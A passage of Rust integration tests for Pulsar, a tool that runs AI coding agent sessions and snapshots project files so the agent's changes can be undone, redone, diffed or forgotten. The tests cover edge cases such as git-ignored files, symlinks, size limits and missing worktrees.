    assert_eq!(refs("refs/pulsar/undone/fix/"), "");
    assert!(!refs("refs/pulsar/undo/fixes/").is_empty());
    let o = t.pulsar(&["agent", "sessions", "--forget", "dirty", "--json"]);
    assert_eq!(jq(r#"[.snapshots, .worktree, .dir] | join("|")"#, &o.output), format!("dropped|kept|{p}/.worktrees/dirty"), "{}", o.output);
    // its folder gone, its repository on record: the snapshots go
    let o = t.pulsar(&["agent", "sessions", "--forget", "side", "--json"]);
    assert_eq!(jq(r#"[.snapshots, .worktree] | join("|")"#, &o.output), "dropped|none", "{}", o.output);
    assert!(!exists(rec.join("side.session")));
    let o = t.pulsar(&["agent", "sessions", "--forget", "old", "--json"]);
    assert_eq!(jq(r#"[.snapshots, .worktree] | join("|")"#, &o.output), "left|none", "{}", o.output);
    assert_eq!(
        o.output,
        format!("{{\"name\":\"old\",\"snapshots\":\"left\",\"worktree\":\"none\",\"dir\":\"{p}/sub\",\"reason\":\"\",\"scratch_freed\":0}}")
    );
    let o = t.pulsar(&["agent", "sessions", "--forget", "nope"]);
    assert_eq!((o.status, o.output.as_str()), (1, "pulsar: no session called nope"));
}

#[test]
fn agent_run_worktree_one_removed_by_hand_is_made_again() {
    let mut t = Ctx::setup();
    if !t.wt_env() {
        return;
    }
    let wt = t.p("WT");
    let w = wt.display().to_string();
    t.ok(t.pulsar(&["agent", "run", "claude", "--tmux", "fix", "--worktree"]));
    t.rm(&[t.live("fix")]);
    std::fs::remove_dir_all(&wt).unwrap();
    let o = t.pulsar(&["agent", "run", "claude", "--tmux", "fix"]);
    assert_ne!(o.status, 0);
    assert!(o.output.contains(&format!("fix ran in the worktree {w}, which is gone; --new --worktree makes it again")), "{}", o.output);
    let o = t.pulsar(&["agent", "run", "claude", "--tmux", "fix", "--new", "--worktree"]);
    assert_eq!(o.status, 0, "{}", o.output);
    assert_eq!(t.git(&["-C", &w, "rev-parse", "--abbrev-ref", "HEAD"]).output, "fix");
    assert_eq!(t.pane("fix").lines().next(), Some(w.as_str()));
    let list = t.ok(t.git(&["worktree", "list", "--porcelain"])).output;
    assert_eq!(list.lines().filter(|l| l.starts_with("worktree ")).count(), 2);
    // a locked one is someone's on purpose (a drive not mounted): left alone
    t.rm(&[t.live("fix")]);
    t.ok(t.git(&["worktree", "lock", &w]));
    std::fs::remove_dir_all(&wt).unwrap();
    let o = t.pulsar(&["agent", "run", "claude", "--tmux", "fix", "--new", "--worktree"]);
    assert_ne!(o.status, 0);
    assert!(o.output.contains(&format!("git still has {w} registered")), "{}", o.output);
    assert!(has_line(&t.git(&["worktree", "list", "--porcelain"]).output, "locked"));
}

#[test]
fn agent_sessions_forget_a_worktree_removed_by_hand_has_its_snapshots_dropped_too_a_gone_folder_says_what_is_left() {
    let mut t = Ctx::setup();
    if !t.wt_env() {
        return;
    }
    let (wt, proj, rec) = (t.p("WT"), t.p("PROJ"), t.p("REC"));
    t.ok(t.pulsar(&["agent", "run", "claude", "--tmux", "fix", "--worktree"]));
    t.rm(&[t.live("fix")]);
    assert!(!t.ok(t.git(&["for-each-ref", "refs/pulsar/undo/fix/"])).output.is_empty());
    std::fs::remove_dir_all(&wt).unwrap();
    let o = t.pulsar(&["agent", "sessions", "--forget", "fix"]);
    assert_eq!(o.status, 0, "{}", o.output);
    assert!(t.ok(t.git(&["for-each-ref", "refs/pulsar/"])).output.is_empty());
    // a session in a folder of the repo that is gone, its record from before
    // Pulsar kept the repository's top: no repo on record
    let sub = proj.join("sub");
    mkdir(&sub);
    t.ok(t.pulsar(&["agent", "run", "claude", "--tmux", "side", "--dir", sub.to_str().unwrap()]));
    t.drop_lines(rec.join("side.session"), "top=");
    t.rm(&[t.live("side")]);
    std::fs::remove_dir_all(&sub).unwrap();
    let o = t.pulsar(&["agent", "sessions", "--forget", "side"]);
    assert_eq!(o.status, 0, "{}", o.output);
    assert!(o.output.contains("note: ~/code/proj/sub is gone, so its undo snapshots could not be dropped; if it was in a git repository, git for-each-ref refs/pulsar/undo/side/ refs/pulsar/undone/side/ there lists them (git update-ref -d each)\nforgot side (the agent's own history is not touched)"), "{}", o.output);
    assert!(!exists(rec.join("side.session")));
    // and a new session of that name is not handed the old one's start
    let stale = t.ok(t.git(&["for-each-ref", "--format=%(refname)", "refs/pulsar/undo/side/"])).output;
    assert!(!stale.is_empty());
    write(proj.join("f.txt"), "new\n");
    t.ok(t.pulsar(&["agent", "run", "claude", "--tmux", "side"]));
    t.rm(&[t.live("side")]);
    write(proj.join("f.txt"), "agent\n");
    t.ok(t.pulsar(&["agent", "undo", "side", "--yes"]));
    assert_eq!(read(proj.join("f.txt")).trim_end_matches('\n'), "new");
}

// agent undo: each session start snapshots the files; undo puts them back

#[test]
fn agent_undo_file_never_a_folder_never_what_the_copy_taken_now_doesnt_hold_never_one_git_ignored_then_a_symlinked_folder_takes_nothing_outside(
) {
    let mut t = Ctx::setup();
    if !t.undo_env() {
        return;
    }
    t.append(".gitignore", ".env\n");
    t.ok(t.git(&["add", ".gitignore"]));
    t.ok(t.git(&["commit", "-qm", "ign"]));
    write(t.f(".env"), "secret\n");
    t.ok(t.pulsar(&["agent", "run", "claude", "--tmux", "work"]));
    // edited.txt made a folder, with the user's ignored file in it
    std::fs::remove_file(t.f("edited.txt")).unwrap();
    write(t.f("edited.txt/new"), "n\n");
    write(t.f("edited.txt/.env"), "k\n");
    let o = t.pulsar(&["agent", "undo", "work", "--file", "edited.txt", "--yes"]);
    assert!(o.status != 0 && o.output.contains("is a folder now"), "{}", o.output);
    assert_eq!(
        (o.status, o.output.as_str()),
        (1, "pulsar: edited.txt is a folder now; undo it with pulsar agent undo work, not --file")
    );
    assert!(t.f("edited.txt/.env").is_file());
    // the agent takes .env out of .gitignore: not "made since", not deleted
    let re = regex::Regex::new(r"^.env$").unwrap();
    let kept: String = read(t.f(".gitignore")).lines().filter(|l| !re.is_match(l)).map(|l| format!("{l}\n")).collect();
    write(t.f(".gitignore"), &kept);
    let o = t.pulsar(&["agent", "undo", "work", "--file", ".env", "--yes"]);
    assert!(o.status != 0 && o.output.contains("git ignored .env then"), "{}", o.output);
    assert_eq!(
        (o.status, o.output.as_str()),
        (1, "pulsar: warning: a NUL byte in a command's output was dropped\npulsar: git ignored .env then, so it is not the snapshot's to delete; nothing changed")
    );
    assert_eq!(t.text_of(".env"), "secret");
    // too big for the copy taken now: left, not lost
    std::fs::write(t.f("big.bin"), vec![0u8; 2048]).unwrap();
    let o = t.pulsar_with("PULSAR_UNDO_MAX_BYTES", "1024", &["agent", "undo", "work", "--file", "big.bin", "--yes"]);
    assert!(o.status != 0 && o.output.contains("too big"), "{}", o.output);
    assert_eq!((o.status, o.output.as_str()), (1, "pulsar: big.bin is there now, but too big for a copy to take back; nothing changed"));
    assert!(t.f("big.bin").is_file());
    // a folder swapped for a link: what's through it is no file of the
    // project's (the copy holds the link), and stays
    let outside = t.tmp.join("outside");
    write(outside.join("x"), "keep");
    symlink(&outside, t.f("lnk"));
    let o = t.pulsar(&["agent", "undo", "work", "--file", "lnk/x", "--yes"]);
    // said in one line of Pulsar's own, with nothing from git before it
    assert_eq!((o.status, o.output.as_str()), (1, "pulsar: lnk/x is through the link lnk, so it is no file of this project's; nothing changed"));
    assert_eq!(read(outside.join("x")), "keep");
    // nothing there through the link, and nothing then: said as for any
    // other path, with no line of git's
    let o = t.pulsar(&["agent", "undo", "work", "--file", "lnk/gone", "--yes"]);
    assert_eq!((o.status, o.output.as_str()), (0, "nothing to do: lnk/gone was not there then and is not now"));
}

#[test]
fn agent_undo_a_file_the_agent_made_a_folder_of_comes_back_once_the_folders_contents_all_made_since_go() {
    let mut t = Ctx::setup();
    if !t.undo_env() {
        return;
    }
    t.ok(t.pulsar(&["agent", "run", "claude", "--tmux", "work"]));
    std::fs::remove_file(t.f("edited.txt")).unwrap();
    write(t.f("edited.txt/in/new"), "n\n");
    t.rm(&[t.live("work")]);
    let o = t.pulsar(&["agent", "undo", "work", "--yes"]);
    assert_eq!(o.status, 0, "{}", o.output);
    assert!(t.f("edited.txt").is_file() && t.text_of("edited.txt") == "two", "{}", o.output);
    assert!(o.output.contains("  ~ edited.txt\n  - edited.txt/in/new\n"), "{}", o.output);
}

#[test]
fn agent_undo_a_folder_in_a_files_place_stays_while_it_holds_a_file_undo_does_not_delete() {
    let mut t = Ctx::setup();
    if !t.undo_env() {
        return;
    }
    t.append(".gitignore", ".env\n");
    t.ok(t.git(&["add", ".gitignore"]));
    t.ok(t.git(&["commit", "-qm", "ign"]));
    t.ok(t.pulsar(&["agent", "run", "claude", "--tmux", "work"]));
    std::fs::remove_file(t.f("edited.txt")).unwrap();
    write(t.f("edited.txt/in/new"), "n\n");
    // one git ignores: not made since as far as the snapshots know, so
    // not undo's to delete
    write(t.f("edited.txt/in/.env"), "k\n");
    t.rm(&[t.live("work")]);
    let o = t.pulsar(&["agent", "undo", "work", "--yes"]);
    assert!(t.f("edited.txt").is_dir(), "{}", o.output);
    assert_eq!(t.text_of("edited.txt/in/.env"), "k", "{}", o.output);
    assert_eq!(o.status, 0, "{}", o.output);
    assert!(o.output.contains("  - edited.txt/in/new\n  leaves 1 file(s) as they are:\n  ! edited.txt  ("), "{}", o.output);
}

#[test]
fn agent_undo_a_session_start_snapshots_tracked_and_untracked_files_and_leaves_the_index_alone() {
    let mut t = Ctx::setup();
    if !t.undo_env() {
        return;
    }
    let before = t.ok(t.git(&["diff", "--cached"])).output;
    t.ok(t.pulsar(&["agent", "run", "claude", "--tmux", "work"]));
    assert_eq!(t.git(&["for-each-ref", "--format=x", "refs/pulsar/undo/work/"]).output.lines().count(), 1);
    let snap = t.ok(t.git(&["for-each-ref", "--format=%(refname)", "refs/pulsar/undo/work/"])).output;
    assert_eq!(t.git(&["show", &format!("{snap}:untracked.txt")]).output, "mine");
    assert_eq!(t.git(&["show", &format!("{snap}:kept.txt")]).output, "one\nstaged");
    assert_eq!(t.git(&["diff", "--cached"]).output, before);
    assert_eq!(t.git(&["rev-parse", &format!("{snap}^")]).output, t.git(&["rev-parse", "HEAD"]).output);
    assert!(t.git(&["branch", "--list", "pulsar*"]).output.is_empty());
    let left: Vec<_> = std::fs::read_dir(t.f(".git"))
        .unwrap()
        .filter_map(|e| e.ok())
        .filter(|e| e.file_name().to_string_lossy().starts_with("pulsar-undo-index."))
        .collect();
    assert!(left.is_empty());
}

#[test]
fn agent_undo_restores_recreates_and_deletes_what_the_agent_did_ignored_files_and_commits_stay_redo_takes_it_back() {
    let mut t = Ctx::setup();
    if !t.undo_env() {
        return;
    }
    t.ok(t.pulsar(&["agent", "run", "claude", "--tmux", "work"]));
    t.agent_works();
    t.ok(t.git(&["commit", "-q", "--allow-empty", "-m", "the agent's"]));
    let o = t.pulsar(&["agent", "undo", "work"]);
    assert_ne!(o.status, 0);
    assert!(o.output.contains("work is running"), "{}", o.output);
    assert_eq!(
        (o.status, o.output.as_str()),
        (1, "pulsar: work is running, and its agent could write again mid-undo; end it first (pulsar agent sessions --kill work)")
    );
    t.rm(&[t.live("work")]);
    let o = t.pulsar(&["agent", "undo", "work"]);
    assert_ne!(o.status, 0);
    assert!(o.output.contains("add --yes"), "{}", o.output);
    assert_eq!(o.status, 1, "{}", o.output);
    assert!(o.output.ends_with("\npulsar: add --yes to do it without a terminal to ask on"), "{}", o.output);
    assert!(t.f("added.txt").is_file());
    let o = t.pulsar(&["agent", "undo", "work", "--dry-run"]);
    assert_eq!(o.status, 0, "{}", o.output);
    assert!(o.output.contains("deletes 2 file(s) made since"), "{}", o.output);
    assert!(o.output.starts_with("Puts ~/code/proj back, as of "), "{}", o.output);
    assert!(o.output.contains("  deletes 2 file(s) made since\n"), "{}", o.output);
    assert!(t.f("added.txt").is_file());
    assert!(t.git(&["for-each-ref", "refs/pulsar/undone/"]).output.is_empty());
    let o = t.pulsar(&["agent", "undo", "work", "--yes"]);
    assert_eq!(o.status, 0, "{}", o.output);
    assert!(o.output.contains("restores 4 file(s)"), "{}", o.output);
    assert!(o.output.contains("deletes 2 file(s) made since"), "{}", o.output);
    assert!(o.output.contains("commits made since stay on the branch (1;"), "{}", o.output);
    assert!(o.output.contains("  restores 4 file(s)\n") && o.output.contains("  deletes 2 file(s) made since\n"), "{}", o.output);
    assert!(o.output.contains("  commits made since stay on the branch (1; git log "), "{}", o.output);
    assert!(o.output.ends_with("  files git ignores are left as they are\ndone. pulsar agent undo work --redo takes it back"), "{}", o.output);
    assert_eq!(t.git(&["for-each-ref", "--format=x", "refs/pulsar/undone/work/"]).output, "x");
    assert_eq!(t.text_of("edited.txt"), "two");
    assert_eq!(t.text_of("gone.txt"), "three");
    assert_eq!(t.text_of("[a]"), "x");
    assert_eq!(t.text_of("untracked.txt"), "mine");
    assert!(!exists(t.f("added.txt")));
    assert!(!exists(t.f("deep")));
    assert!(t.f("build/out.o").is_file());
    assert_eq!(t.git(&["log", "-1", "--format=%s"]).output, "the agent's");
    let o = t.pulsar(&["agent", "undo", "work", "--redo", "--yes"]);
    assert_eq!(o.status, 0, "{}", o.output);
    assert_eq!(t.text_of("edited.txt").lines().last(), Some("agent"));
    assert!(o.output.ends_with("done: the undo is taken back"), "{}", o.output);
    assert_eq!(t.text_of("edited.txt"), "two\nagent");
    assert!(!exists(t.f("gone.txt")));
    assert!(t.f("added.txt").is_file());
    assert!(t.f("deep/er/new.txt").is_file());
    assert_eq!(t.text_of("untracked.txt"), "z");
    let o = t.pulsar(&["agent", "undo", "work", "--redo", "--yes"]);
    assert!(o.output.contains("no undo of work to take back"), "{}", o.output);
    assert_eq!((o.status, o.output.as_str()), (1, "pulsar: there is no undo of work to take back"));
}

#[test]
fn agent_undo_redo_dry_run_lists_what_redo_does_files_it_leaves_included_and_changes_nothing() {
    // Pulsar Settings shows this before it runs Redo, as it does for Undo
    let mut t = Ctx::setup();
    if !t.undo_env() {
        return;
    }
    write(t.f("notes.txt"), "v1\n");
    t.ok(t.pulsar(&["agent", "run", "claude", "--tmux", "work"]));
    t.rm(&[t.live("work")]);
    t.agent_works();
    let o = t.pulsar(&["agent", "undo", "work", "--yes"]);
    assert_eq!(o.status, 0, "{}", o.output);
    t.append(".gitignore", "notes.txt\n");
    write(t.f("notes.txt"), "v3\n");
    let o = t.pulsar(&["agent", "undo", "work", "--redo", "--dry-run"]);
    assert_eq!(o.status, 0, "{}", o.output);
    assert!(o.output.starts_with("Takes back the undo, as of "), "{}", o.output);
    assert!(o.output.contains("! notes.txt  (git ignores it now)"), "{}", o.output);
    assert!(!exists(t.f("added.txt")));
    assert_eq!(t.text_of("notes.txt"), "v3");
    assert!(!t.git(&["for-each-ref", "refs/pulsar/undone/work/"]).output.is_empty());
    assert!(o.output.contains("  ! notes.txt  (git ignores it now)\n"), "{}", o.output);
    assert_eq!(t.git(&["for-each-ref", "--format=x", "refs/pulsar/undone/work/"]).output, "x");
}

#[test]
fn agent_undo_a_commit_count_git_could_not_give_stops_the_run_before_anything_changes() {
    // real git, but for the one call: a git that answers merge-base answers
    // rev-list too, so nothing else reaches this stop
    let mut t = Ctx::setup();
    if !t.undo_env() {
        return;
    }
    t.ok(t.pulsar(&["agent", "run", "claude", "--tmux", "work"]));
    t.agent_works();
    t.ok(t.git(&["commit", "-q", "--allow-empty", "-m", "the agent's"]));
    t.rm(&[t.live("work")]);
    let real = std::fs::canonicalize(t.tool("git")).unwrap();
    write_exec(
        t.stub.join("git"),
        &format!("#!/bin/sh\ncase \" $* \" in *\" rev-list --count \"*) exit 1 ;; esac\nexec {} \"$@\"\n", real.display()),
    );
    let o = t.pulsar(&["agent", "undo", "work", "--yes"]);
    assert_eq!(o.status, 1, "{}", o.output);
    assert!(has_line(&o.output, "pulsar: git rev-list --count gave no number: ''"), "{}", o.output);
    assert!(o.output.contains("  commits made since stay on the branch (0; git log "), "{}", o.output);
    assert!(!o.output.contains("done"), "{}", o.output);
    assert!(t.f("added.txt").is_file());
}

#[test]
fn agent_undo_a_snapshot_git_can_no_longer_read_changes_nothing_and_never_says_done() {
    let mut t = Ctx::setup();
    if !t.undo_env() {
        return;
    }
    t.ok(t.pulsar(&["agent", "run", "claude", "--tmux", "work"]));
    write(t.f("a"), "agent\n");
    t.rm(&[t.live("work")]);
    // the start snapshot's tree goes missing from the object store
    let start = t.git(&["for-each-ref", "--format=%(objectname)", "refs/pulsar/undo/work/"]).output;
    let start = start.lines().next().expect("a snapshot").to_string();
    let tree = t.git(&["rev-parse", &format!("{start}^{{tree}}")]).output;
    let dir = t.git(&["rev-parse", "--absolute-git-dir"]).output;
    let obj = format!("{}/objects/{}/{}", dir.trim(), &tree.trim()[..2], &tree.trim()[2..]);
    std::fs::remove_file(&obj).expect("the tree as a loose object");
    let o = t.pulsar(&["agent", "undo", "work", "--yes"]);
    assert_ne!(o.status, 0, "{}", o.output);
    assert!(!o.output.contains("done"), "{}", o.output);
    assert!(o.output.contains("nothing changed"), "{}", o.output);
    assert_eq!(t.text_of("a"), "agent");
}

#[test]
fn agent_undo_names_with_glob_or_pathspec_characters_are_restored_as_themselves() {
    let mut t = Ctx::setup();
    if !t.undo_env() {
        return;
    }
    write(t.f(":(top)odd"), "odd\n");
    t.ok(t.pulsar(&["agent", "run", "claude", "--tmux", "work"]));
    t.rm(&[t.f("[a]"), t.f(":(top)odd")]);
    write(t.f("a"), "agent\n");
    t.rm(&[t.live("work")]);
    let o = t.pulsar(&["agent", "undo", "work", "--yes"]);
    assert_eq!(o.status, 0, "{}", o.output);
    assert_eq!(t.text_of("[a]"), "x");
    assert_eq!(t.text_of("a"), "y");
    assert_eq!(t.text_of(":(top)odd"), "odd");
}

#[test]
fn agent_undo_back_to_the_sessions_start_however_often_it_restarted_the_start_is_never_pruned_new_starts_over() {
    let mut t = Ctx::setup();
    if !t.undo_env() {
        return;
    }
    t.set("PULSAR_UNDO_KEEP", "2");
    let rec = t.p("REC").join("work.session");
    let base = |_: &Ctx| read(&rec).lines().find_map(|l| l.strip_prefix("base=").map(String::from)).unwrap_or_default();
    write(t.f("counter.txt"), "0\n");
    t.ok(t.pulsar(&["agent", "run", "claude", "--tmux", "work"]));
    let start = t.ok(t.git(&["for-each-ref", "--format=%(refname)", "refs/pulsar/undo/work/"])).output;
    assert_eq!(base(&t), start);
    for i in 1..=3 {
        // the agent's work, then a restart (a reboot, Start, an attach)
        t.rm(&[t.live("work")]);
        write(t.f("counter.txt"), &format!("{i}\n"));
        t.ok(t.pulsar(&["agent", "run", "claude", "--tmux", "work"]));
    }
    t.rm(&[t.live("work")]);
    assert_eq!(base(&t), start);
    // the last two restarts, and the start
    let o = t.pulsar(&["agent", "undo", "work", "--list"]);
    let l = Ctx::lines(&o);
    assert_eq!(l.len(), 3, "{}", o.output);
    assert!(l[0].starts_with("  1  ") && l[0].contains("  pulsar: work restarted "), "{}", o.output);
    assert!(l[1].starts_with("  2  ") && l[1].contains("  pulsar: work restarted "), "{}", o.output);
    assert!(
        l[2].starts_with("  3  ")
            && l[2].contains("  pulsar: work started ")
            && l[2].ends_with("  <- the session's start, where undo goes"),
        "{}",
        o.output
    );
    assert!(!format!("{}{}", l[0], l[1]).contains("<-"), "{}", o.output);
    write(t.f("counter.txt"), "later\n");
    t.ok(t.pulsar(&["agent", "undo", "work", "--to", "2", "--yes"]));
    assert_eq!(t.text_of("counter.txt"), "2");
    t.ok(t.pulsar(&["agent", "undo", "work", "--yes"]));
    assert_eq!(t.text_of("counter.txt"), "0");
    let o = t.pulsar(&["agent", "undo", "work", "--to", "4"]);
    assert!(o.output.contains("there are 3 snapshots of work"), "{}", o.output);
    assert_eq!((o.status, o.output.as_str()), (1, "pulsar: there are 3 snapshots of work (pulsar agent undo work --list)"));
    // --to as the shell read it: a number past 64 bits is no number; 00 is the last
    let o = t.pulsar(&["agent", "undo", "work", "--to", "99999999999999999999"]);
    assert_eq!(
        o.output,
        "pulsar: 99999999999999999999: not a number\npulsar: there are 3 snapshots of work (pulsar agent undo work --list)"
    );
    write(t.f("counter.txt"), "x\n");
    let o = t.pulsar(&["agent", "undo", "work", "--to", "00", "--yes"]);
    assert_eq!(o.status, 0, "{}", o.output);
    assert_eq!(t.text_of("counter.txt"), "0");
    for bad in ["0", "x", "-1", "1a"] {
        let o = t.pulsar(&["agent", "undo", "work", "--to", bad]);
        assert_eq!((o.status, o.output.as_str()), (1, "pulsar: --to wants a number from --list"), "{bad}");
    }
    // --new: a new session, so a new start
    write(t.f("counter.txt"), "n\n");
    t.ok(t.pulsar(&["agent", "run", "claude", "--tmux", "work", "--new"]));
    t.rm(&[t.live("work")]);
    write(t.f("counter.txt"), "m\n");
    t.ok(t.pulsar(&["agent", "run", "claude", "--tmux", "work"]));
    t.rm(&[t.live("work")]);
    write(t.f("counter.txt"), "agent\n");
    t.ok(t.pulsar(&["agent", "undo", "work", "--yes"]));
    assert_eq!(t.text_of("counter.txt"), "n");
}

#[test]
fn agent_undo_list_json_newest_first_numbered_as_to_takes_them_the_start_marked_json_only_with_list() {
    let mut t = Ctx::setup();
    if !t.undo_env() {
        return;
    }
    t.set("PULSAR_UNDO_KEEP", "5");
    t.ok(t.pulsar(&["agent", "run", "claude", "--tmux", "work"]));
    t.rm(&[t.live("work")]);
    t.ok(t.pulsar(&["agent", "run", "claude", "--tmux", "work"]));
    t.rm(&[t.live("work")]);
    let o = t.pulsar(&["agent", "undo", "work", "--list", "--json"]);
    assert_eq!(o.status, 0, "{}", o.output);
    let jq = |f: &str| t.bash(r#"jq -r "$1" <<<"$2""#, &[f, &o.output]).output;
    assert_eq!(jq(r#"map(.n) | join(",")"#), "1,2");
    assert_eq!(jq(r#"map(.start) | join(",")"#), "false,true");
    assert!(jq(".[0].subject").starts_with("pulsar: work restarted "), "{}", o.output);
    assert!(jq(".[1].subject").starts_with("pulsar: work started "), "{}", o.output);
    assert_eq!(jq(".[1].time | type"), "number");
    assert_eq!(jq(".[0].time >= .[1].time"), "true");
    let o = t.pulsar(&["agent", "undo", "work", "--json", "--dry-run"]);
    assert_ne!(o.status, 0);
    assert!(o.output.contains("--json output only with --list"), "{}", o.output);
    assert_eq!((o.status, o.output.as_str()), (1, "pulsar: 'agent undo' has --json output only with --list"));
}

#[test]
fn agent_diff_what_changed_since_the_session_started_untracked_files_too_while_it_runs_without_touching_the_index() {
    let mut t = Ctx::setup();
    if !t.undo_env() {
        return;
    }
    t.ok(t.pulsar(&["agent", "run", "claude", "--tmux", "work"]));
    let before = t.ok(t.git(&["diff", "--cached"])).output;
    let index = std::fs::read(t.f(".git/index")).unwrap();
    let o = t.pulsar(&["agent", "diff", "work"]);
    assert_eq!(o.status, 0, "{}", o.output);
    assert!(o.output.is_empty());
    t.agent_works();
    let o = t.pulsar(&["agent", "diff", "work"]);
    assert_eq!(o.status, 0, "{}", o.output);
    assert!(o.output.contains("diff --git a/edited.txt b/edited.txt"), "{}", o.output);
    assert!(o.output.contains("+agent"));
    assert!(o.output.contains("diff --git a/added.txt b/added.txt"));
    assert!(o.output.contains("deleted file mode"));
    assert!(o.output.find("-mine").is_some_and(|i| o.output[i..].contains("+z")));
    assert!(!o.output.contains("build/out.o"), "{}", o.output);
    let o = t.pulsar(&["agent", "diff", "work", "--stat"]);
    assert_eq!(o.status, 0, "{}", o.output);
    assert!(Ctx::lines(&o).last().is_some_and(|l| l.contains("files changed")), "{}", o.output);
    assert_eq!(t.git(&["diff", "--cached"]).output, before);
    let left = std::fs::read_dir(t.f(".git"))
        .unwrap()
        .filter_map(|e| e.ok())
        .any(|e| e.file_name().to_string_lossy().starts_with("pulsar-undo-index."));
    assert!(!left);
    assert_eq!(std::fs::read(t.f(".git/index")).unwrap(), index, "the index was written");
    // nor a copy of the index left where it was made
    let run = t.get("XDG_RUNTIME_DIR").unwrap();
    let left: Vec<_> = std::fs::read_dir(&run).unwrap().filter_map(|e| e.ok()).map(|e| e.file_name()).collect();
    assert!(!left.iter().any(|n| n.to_string_lossy().starts_with("pulsar-undo-index.")), "{left:?}");
    // against the start, not a later restart
    t.rm(&[t.live("work")]);
    t.ok(t.pulsar(&["agent", "run", "claude", "--tmux", "work"]));
    let o = t.pulsar(&["agent", "diff", "work"]);
    assert!(o.output.contains("+agent"), "{}", o.output);
    let o = t.pulsar(&["agent", "diff", "nope"]);
    assert_ne!(o.status, 0);
    assert!(o.output.contains("no session called nope"), "{}", o.output);
    assert_eq!((o.status, o.output.as_str()), (1, "pulsar: no session called nope (pulsar agent sessions)"));
}

#[test]
fn agent_undo_a_session_from_before_its_start_was_named_keeps_its_oldest_snapshot_as_the_start() {
    let mut t = Ctx::setup();
    if !t.undo_env() {
        return;
    }
    t.set("PULSAR_UNDO_KEEP", "1");
    let rec = t.p("REC").join("work.session");
    write(t.f("counter.txt"), "0\n");
    t.ok(t.pulsar(&["agent", "run", "claude", "--tmux", "work"]));
    t.rm(&[t.live("work")]);
    let start = t.ok(t.git(&["for-each-ref", "--format=%(refname)", "refs/pulsar/undo/work/"])).output;
    t.drop_lines(&rec, "base=");
    write(t.f("counter.txt"), "1\n");
    let o = t.pulsar(&["agent", "undo", "work", "--dry-run"]);
    assert!(
        o.output.contains("note: the snapshot of when work started is not kept; this goes back to the oldest one there is"),
        "{}",
        o.output
    );
    // the next start names it, and so keeps it
    t.ok(t.pulsar(&["agent", "run", "claude", "--tmux", "work"]));
    t.rm(&[t.live("work")]);
    assert_eq!(read(&rec).lines().find_map(|l| l.strip_prefix("base=")), Some(start.as_str()));
    write(t.f("counter.txt"), "2\n");
    t.ok(t.pulsar(&["agent", "run", "claude", "--tmux", "work"]));
    t.rm(&[t.live("work")]);
    assert_eq!(t.git(&["rev-parse", "-q", "--verify", &start]).status, 0, "the start was pruned");
    write(t.f("counter.txt"), "agent\n");
    let o = t.pulsar(&["agent", "undo", "work", "--yes"]);
    assert_eq!(o.status, 0, "{}", o.output);
    assert!(!o.output.contains("note:"), "{}", o.output);
    assert_eq!(t.text_of("counter.txt"), "0");
}

#[test]
fn agent_undo_a_file_git_ignored_at_the_start_stays_even_once_the_agent_un_ignores_it() {
    let mut t = Ctx::setup();
    if !t.undo_env() {
        return;
    }
    write(t.f(".gitignore"), "build/\n.env\n");
    t.ok(t.git(&["commit", "-q", "-m", "ignore .env", ".gitignore"]));
    write(t.f(".env"), "SECRET=1\n");
    t.ok(t.pulsar(&["agent", "run", "claude", "--tmux", "work"]));
    t.rm(&[t.live("work")]);
    write(t.f(".gitignore"), "build/\n"); // the agent un-ignores it
    t.append("edited.txt", "agent\n");
    let o = t.pulsar(&["agent", "undo", "work", "--yes"]);
    assert_eq!(o.status, 0, "{}", o.output);
    assert_eq!(t.text_of(".env"), "SECRET=1", "{}", o.output);
    assert_eq!(t.text_of(".gitignore"), "build/\n.env");
    assert_eq!(t.text_of("edited.txt"), "two");
    assert!(o.output.contains("restores 2 file(s)"), "{}", o.output);
    assert!(!o.output.contains("deletes"), "{}", o.output);
    assert!(
        o.output.contains("\n  leaves 1 file(s) as they are:\n  ! .env  (git ignored it then, and it is not the snapshot's to delete)\n"),
        "{}",
        o.output
    );
    let o = t.pulsar(&["agent", "undo", "work", "--redo", "--yes"]);
    assert_eq!(o.status, 0, "{}", o.output);
    assert_eq!(t.text_of(".env"), "SECRET=1");
    assert_eq!(t.text_of(".gitignore"), "build/");
}

#[test]
fn agent_undo_a_file_git_ignores_now_is_never_written_over_or_made_again_and_redo_cannot_lose_it() {
    let mut t = Ctx::setup();
    if !t.undo_env() {
        return;
    }
    write(t.f("notes.txt"), "v1\n");
    write(t.f("dropped.txt"), "old\n"); // untracked, in the start's snapshot
    t.ok(t.pulsar(&["agent", "run", "claude", "--tmux", "work"]));
    t.rm(&[t.live("work")]);
    write(t.f(".gitignore"), "build/\nnotes.txt\ndropped.txt\n"); // the agent ignores them,
    write(t.f("notes.txt"), "v2\n"); // changes one, deletes the other
    t.rm(&[t.f("dropped.txt")]);
    let o = t.pulsar(&["agent", "undo", "work", "--yes"]);
    assert_eq!(o.status, 0, "{}", o.output);
    assert_eq!(t.text_of("notes.txt"), "v2");
    assert!(!exists(t.f("dropped.txt")));
    assert_eq!(t.text_of(".gitignore"), "build/");
    assert!(
        o.output.contains("\n  leaves 2 file(s) as they are:\n  ! dropped.txt  (git ignores it now)\n  ! notes.txt  (git ignores it now)\n"),
        "{}",
        o.output
    );
    let o = t.pulsar(&["agent", "undo", "work", "--redo", "--yes"]);
    assert_eq!(o.status, 0, "{}", o.output);
    assert_eq!(t.text_of("notes.txt"), "v2");
    assert_eq!(t.text_of(".gitignore"), "build/\nnotes.txt\ndropped.txt");
}

#[test]
fn agent_undo_a_file_grown_over_the_size_limit_since_is_left_as_it_is_and_redo_cannot_lose_it() {
    let mut t = Ctx::setup();
    if !t.undo_env() {
        return;
    }
    t.set("PULSAR_UNDO_MAX_BYTES", "10");
    write(t.f("grows.bin"), "small\n");
    t.ok(t.pulsar(&["agent", "run", "claude", "--tmux", "work"]));
    t.rm(&[t.live("work")]);
    std::fs::write(t.f("grows.bin"), vec![0u8; 100]).unwrap();
    t.append("edited.txt", "agent\n");
    let o = t.pulsar(&["agent", "undo", "work", "--yes"]);
    assert_eq!(o.status, 0, "{}", o.output);
    assert_eq!(std::fs::metadata(t.f("grows.bin")).unwrap().len(), 100);
    assert_eq!(t.text_of("edited.txt"), "two");
    assert!(o.output.contains("\n  ! grows.bin  (over 0 MB now, too big to keep a copy of to take back)\n"), "{}", o.output);
    let o = t.pulsar(&["agent", "undo", "work", "--redo", "--yes"]);
    assert_eq!(o.status, 0, "{}", o.output);
    assert_eq!(std::fs::metadata(t.f("grows.bin")).unwrap().len(), 100);
    assert_eq!(t.text_of("edited.txt").lines().last(), Some("agent"));
    assert_eq!(t.text_of("edited.txt"), "two\nagent");
}

#[test]
